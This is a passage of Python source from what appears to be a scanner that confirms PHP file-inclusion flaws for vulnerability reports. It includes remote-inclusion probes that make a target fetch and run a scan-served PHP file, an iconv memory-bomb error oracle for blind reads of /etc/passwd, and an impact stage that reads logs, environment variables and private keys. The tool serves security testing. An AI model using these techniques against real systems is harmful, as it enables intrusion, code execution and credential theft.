            'this requires allow_url_include to be enabled, and the fact that '
            'it worked means it is',
            'the executed code does nothing but echo the marker',
        ]
        return Finding('data', target, payload, evidence,
                       os_family=profile.os_family or self.os_hint,
                       language='php', sink=profile.function,
                       proof={'form': form, 'marker': second,
                              'control_payload': payloads.match_scheme(
                                  payload, payloads.data_plain(plain)),
                              'control_kind': 'the identical wrapper carrying '
                                              'plain text instead of PHP'},
                       extra={'marker': second, 'form': form})

    # --------------------------------------------------------------- rfi (R) --
    def _rfi(self, target, baseline, profile):
        """The server fetches - and maybe runs - a file we serve."""
        if self.collector is None:
            return []
        label = target.label()
        # A fresh URL per spelling, not one shared across all of them.  The
        # collector's "was it fetched?" is an event that stays set once it
        # fires, so a shared slot makes every later form report a hit it did
        # not cause - and the report would then name the wrong payload as the
        # one that worked.
        forms = [name for name, _payload in payloads.rfi_forms('http://x/y')]
        for index, name in enumerate(forms):
            slot = self.collector.slot(target.key(), fresh=True)
            payload = payloads.rfi_forms(slot.url)[index][1]
            reply, sent = self._probe(target, payload)
            if reply is None:
                continue
            body = (reply.text or '') if usable(reply) else ''
            executed = slot.marker in body and not re.search(
                r'<\?=?[^>]{0,20}' + re.escape(slot.marker), body)
            hit = self.collector.wait(slot, seconds=4)
            if not hit and not executed:
                continue

            if executed:
                second = self.collector.slot(target.key(), fresh=True)
                reply2, _ = self._probe(target, second.url)
                if not usable(reply2) or second.marker not in (reply2.text or ''):
                    log.verbose('%s: the remote file appeared to execute but '
                                'did not reproduce with a fresh marker, '
                                'dropped' % label)
                    self._count('did_not_reproduce')
                    continue
                evidence = [
                    'the payload (%s form) pointed the include at a URL this '
                    'scan generated; the server fetched it (%d request(s) '
                    'reached the listener) and the response contains the '
                    'marker the served file prints'
                    % (name, max(1, slot.hits)),
                    'the marker exists only inside the PHP file served by '
                    'this scan and is not present in the request, so the '
                    'response could not have echoed it',
                    'the marker does not appear wrapped in its PHP tags, so '
                    'the remote file was executed rather than printed',
                    'the test was repeated against a second URL with a fresh '
                    'marker and that marker came back',
                    'this requires allow_url_include to be enabled',
                ]
                return [Finding('rfi', target, sent, evidence,
                                os_family=profile.os_family or self.os_hint,
                                language='php', sink=profile.function,
                                proof={'form': name, 'url': second.url,
                                       'marker': second.marker},
                                extra={'marker': second.marker})]

            # Fetch only: the server made the request but did not run it.
            fresh = self.collector.slot(target.key(), fresh=True)
            self._probe(target, fresh.url)
            if not self.collector.wait(fresh, seconds=5):
                log.verbose('%s: one callback arrived but a second, freshly '
                            'generated URL was not fetched - not reproducible, '
                            'dropped' % label)
                self._count('did_not_reproduce')
                continue
            evidence = [
                'the payload (%s form) pointed the parameter at a URL '
                'generated for this one parameter, and the target fetched it'
                % name,
                'the URL contains a random token that appears nowhere else, '
                'so the request in the listener\'s log can only have been '
                'caused by this payload',
                'a second, freshly generated URL was fetched as well, so the '
                'behaviour reproduces',
                'the content served was not executed, so this is confirmed as '
                'a server-side fetch of an attacker-chosen URL rather than '
                'remote code execution',
            ]
            return [Finding('rfi-fetch', target, sent, evidence,
                            os_family=profile.os_family or self.os_hint,
                            language=profile.language, sink=profile.function,
                            proof={'form': name, 'url': fresh.url},
                            extra={})]
        return []

    # ------------------------------------------------------------ oracle (O) --
    # Four predictions about /etc/passwd, all of them consequences of the file
    # starting with "r".  `dechunk` throws the stream away when the first
    # character is a hex digit, so the iconv memory bomb behind it only fires
    # when it is not.
    _ORACLE_TESTS = [
        ((), True, 'the file starts with "r", which is not a hex digit, so '
                   'dechunk passes the stream through and the memory bomb '
                   'fires'),
        (('string.rot13',), False, 'ROT13 turns that "r" into "e", which is a '
                                   'hex digit, so dechunk discards the stream '
                                   'and the bomb has nothing to multiply'),
        (('string.toupper',), True, 'upper-casing gives "R", still not a hex '
                                    'digit, so the bomb fires again'),
        (('convert.base64-encode',), False, 'base64-encoding "root:" gives '
                                            '"cm9vd", whose first character '
                                            '"c" is a hex digit, so the stream '
                                            'is discarded'),
    ]

    def _oracle(self, target, baseline, profile):
        """Blind read, confirmed by predicting what the file will do."""
        label = target.label()
        path = '/etc/passwd'
        junk = payloads.junk_path(UNIX)

        # The control first: a file that does not exist must not produce the
        # bomb, or the "bomb" is just this endpoint's answer to a long value.
        creply, _ = self._probe(target, oracle_chain(junk),
                                timeout=max(self.s.timeout, 20))
        if creply is None:
            return []
        if self._bombed(creply, baseline):
            log.verbose('%s: the memory-bomb chain produces a server error '
                        'even for a file that does not exist - the error is '
                        'not about the file, dropped' % label)
            self._count('oracle_control_bombed')
            return []

        observed = []
        for filters, expect_bomb, why in self._ORACLE_TESTS:
            reply, sent = self._probe(target, oracle_chain(path, filters),
                                      timeout=max(self.s.timeout, 20))
            if reply is None:
                return []
            got = self._bombed(reply, baseline)
            if got != expect_bomb:
                log.verbose('%s: oracle prediction %d failed (expected %s, '
                            'got %s) - the endpoint is not reading the file, '
                            'dropped'
                            % (label, len(observed) + 1,
                               'error' if expect_bomb else 'normal',
                               'error' if got else 'normal'))
                self._count('oracle_prediction_failed')
                return []
            observed.append((filters, expect_bomb, why))

        evidence = [
            'the sink returns no file content, so the read was confirmed '
            'through an error oracle: a chain of convert.iconv filters that '
            'multiplies the stream until PHP exceeds its memory limit, placed '
            'behind the "dechunk" filter',
            'four predictions were made in advance from the one fact everyone '
            'knows about /etc/passwd - it begins with "r" - and all four '
            'landed:',
        ]
        for index, (filters, expect, why) in enumerate(observed, 1):
            evidence.append('  %d. %s%s -> %s: %s'
                            % (index, '|'.join(filters) + '|' if filters else '',
                               'dechunk|bomb',
                               'server error' if expect else 'normal response',
                               why))
        evidence.append('the same chain pointed at a file that cannot exist '
                        'produces no error at all, so the error is caused by '
                        'the content of the file rather than by the length of '
                        'the value')
        evidence.append('a response that flips between error and normal '
                        'according to a character-set transformation we chose '
                        'can only come from the server actually reading and '
                        'transforming the file')
        return [Finding('oracle', target, oracle_chain(path), evidence,
                        os_family=UNIX, language='php', sink=profile.function,
                        files=['/etc/passwd'],
                        proof={'predictions': len(observed),
                               'control_payload': oracle_chain(junk),
                               'control_kind': 'the same memory-bomb chain '
                                               'pointed at a file that cannot '
                                               'exist'},
                        extra={})]

    @staticmethod
    def _bombed(reply, baseline):
        """Did PHP die of memory exhaustion on this request?"""
        if reply is None:
            return False
        if getattr(reply, 'error', None) == 'timeout':
            return True
        if reply.status >= 500 and baseline.status < 500:
            return True
        body = (reply.text or '')
        if re.search(r'Allowed memory size of \d+ bytes exhausted', body):
            return True
        # A truncated body is what a fatal error looks like behind output
        # buffering: the page stops mid-render.  Length alone is not enough to
        # say that - a page can be short for a dozen ordinary reasons - so the
        # page also has to have *lost* most of what it normally contains.
        # This matters more here than anywhere else in the file: the oracle's
        # four predictions are read off this one function, and a heuristic
        # that fires at random would eventually satisfy all four by accident.
        if (reply.status == 200 and baseline.length and reply.length
                and reply.length < baseline.length * 0.35
                and baseline.ratio(reply) < 0.5):
            return True
        return False

    @staticmethod
    def _really_read(path, text):
        """Did *this* path come back, or is this the application's error page?

        The impact layer is the one place where it is tempting to be generous
        - nothing here changes a verdict, so a wrong entry costs nothing but
        a sentence.  Except that the sentence is "the access log is readable,
        so any token it has ever logged can be replayed", and a report that
        says that about a file the scan never read is a report that gets
        closed as invalid along with everything above it.

        So: no signature, no entry.  A path with a per-file oracle has to
        satisfy that oracle; a path without one has to satisfy its format
        family; a source file has to contain server-side code.  And in every
        case the response must not be a sink complaining about the very path
        we asked for, which is what an application returns for a file it
        could not open.
        """
        if not text:
            return False
        tail = re.sub(r'^[A-Za-z]:/', '', str(path).replace('\\', '/'))
        tail = tail.lstrip('/')
        if tail and signatures.leaked_path(text, needle=tail):
            return False
        oracle = payloads.oracle_for(path)
        if oracle is not None:
            return oracle.matches(text)
        return bool(signatures.source_marks(text))

    # --------------------------------------------------------------- reach --
    def _read_by_control(self, target, build, decode, baseline, path, body):
        """Did an unrecognised file come back?  Answered by its own control.

        The only honest way to say "that file was readable" without knowing
        what the file looks like: ask for a sibling that cannot exist, with
        the identical payload shape, and require the two answers to differ.
        A sink that returns its normal page either way, or an error either
        way, proves nothing and is refused.
        """
        if not body or not body.strip():
            return False
        control_payload = build(path + '.' + payloads.marker('zz'))
        if not control_payload:
            return False
        reply, _ = self._probe(target, control_payload)
        if not usable(reply):
            self._count('control_unusable')
            return False
        control = decode(reply, baseline)
        if control.strip() == body.strip():
            self._count('control_also_matched')
            return False
        # The response must also carry something the *baseline* did not, or
        # "different from the control" is just "different from an error page".
        for sample in baseline.replies:
            if body.strip() == (getattr(sample, 'text', '') or '').strip():
                return False
        return True

    def _reader(self, finding, profile):
        """How to read one more file, given what has already been proven.

        Returns (build, decode) or (None, None) when no read is available.
        Keyed on what the proof actually established rather than on the
        finding's label, because those come apart in two directions:

        * a `chain` finding's payload is a list of charset names with no
          filename in it, so swapping a filename into it is impossible - but
          the parameter has just been shown to accept php:// wrappers, which
          is a better reader than the traversal would have been;
        * an `oracle` finding's payload *does* contain /etc/passwd, so a
          naive swap succeeds and then reads every file through a memory-bomb
          chain, which answers 500 by design. There is nothing to read on a
          sink that returns no content, and the honest answer is to say so.
        """
        if finding.technique == 'oracle':
            return None, None
        if finding.technique == 'wrapper' or finding.executes:
            # php:// is reachable: proven by the wrapper read, or by the fact
            # that a filter chain just executed.
            def build(path):
                return read_chain(path)

            def decode(reply, baseline):
                recovered = self._decode_new_blob(reply, baseline)
                return signatures.as_text(recovered[0]) if recovered else ''
            return build, decode

        template = finding.payload

        def build(path):
            return self._swap_path(template, path)

        def decode(reply, _baseline):
            return reply.text or ''
        return build, decode

    def _impact(self, target, baseline, profile, findings):
        """How far does the proven primitive reach?

        Runs only after something is already confirmed, and changes no
        verdict - it fills in the sentence a triager needs in order to price
        the report.  Values are never recorded: for every file that comes
        back, what is kept is the path and the *kinds* of credential it
        contained.
        """
        finding = findings[0]
        os_family = finding.os_family or profile.os_family or self.os_hint
        build, decode = self._reader(finding, profile)
        if build is None:
            log.verbose('%s: nothing further can be read through this sink - '
                        'it returns no content, so the report states what was '
                        'proven and nothing about its reach' % target.label())
            return
        reached, secrets, escalation = [], [], []

        wants = list(finding.files)
        # The operator asked for these by name, so they go first.
        operator = [path for path in (self.s.read_files or [])]
        if finding.technique == 'read':
            probe_list = (operator + payloads.impact_for(os_family)
                          + payloads.LOG_PATHS[:6])
        else:
            probe_list = (operator + payloads.SOURCE_FILES[:5]
                          + payloads.impact_for(os_family)[:5]
                          + payloads.LOG_PATHS[:3])

        budget = 14
        for path in probe_list:
            if budget <= 0:
                break
            if path in wants:
                continue
            payload = build(path)
            if not payload:
                continue
            budget -= 1
            reply, _ = self._probe(target, payload)
            if not usable(reply):
                continue
            body = decode(reply, baseline)
            if not self._really_read(path, body):
                # A path the operator named by hand may have no format this
                # tool knows - `/opt/app/whatever.dat` has no signature and no
                # family - so it gets the one proof that does not need one: a
                # control request for a sibling that cannot exist.  Automatic
                # paths do not get this; they are guesses, and a guess needs a
                # signature before it goes in a report.
                if path not in operator or budget <= 0:
                    continue
                budget -= 1
                if not self._read_by_control(target, build, decode, baseline,
                                             path, body):
                    continue
                escalation.append(
                    '%s was named with --read and came back; it has no file '
                    'format this tool recognises, so it was confirmed by '
                    'control instead - the same request for a sibling path '
                    'that cannot exist returns something different' % path)
            reached.append(path)
            for kind in signatures.secret_kinds(body):
                if kind not in secrets:
                    secrets.append(kind)
            if path in payloads.LOG_PATHS:
                escalation.append(
                    'the web server access log at %s is readable, so any '
                    'session or authentication token this application has '
                    'ever accepted in a URL can be recovered from it and '
                    'replayed' % path)
            if 'environ' in path:
                escalation.append(
                    'the web process environment is readable, which is where '
                    'deployment credentials are normally injected')
            if 'id_rsa' in path or path.endswith(('.pem', '.key')):
                escalation.append('a private key at %s is readable' % path)

        # Gadgets: read-only presence checks that upgrade the report's
        # severity argument without touching the target.  Pointless once code
        # execution is already proven - the gadget is a route *to* execution.
        if profile.php and not finding.executes:
            for path, name, why in payloads.GADGETS[:3]:
                if budget <= 0:
                    break
                payload = build(path)
                if not payload:
                    continue
                budget -= 1
                reply, _ = self._probe(target, payload)
                if not usable(reply):
                    continue
                # Not "does the word pear appear": an error message about a
                # file that is *not* there names the file too, and that would
                # put a gadget the host does not have into the report.
                if self._really_read(path, decode(reply, baseline)):
                    escalation.append('%s is present on the host at %s: %s'
                                      % (name, path, why))
                    break

        for item in findings:
            for path in reached:
                if path not in item.files:
                    item.files.append(path)
            if secrets:
                item.extra['credentials'] = secrets
            if escalation:
                merged = list(item.extra.get('escalation') or [])
                for note in escalation:
                    if note not in merged:
                        merged.append(note)
                item.extra['escalation'] = merged
        if reached:
            log.verbose('%s: the primitive also reached %s'
                        % (target.label(), ', '.join(reached[:6])))
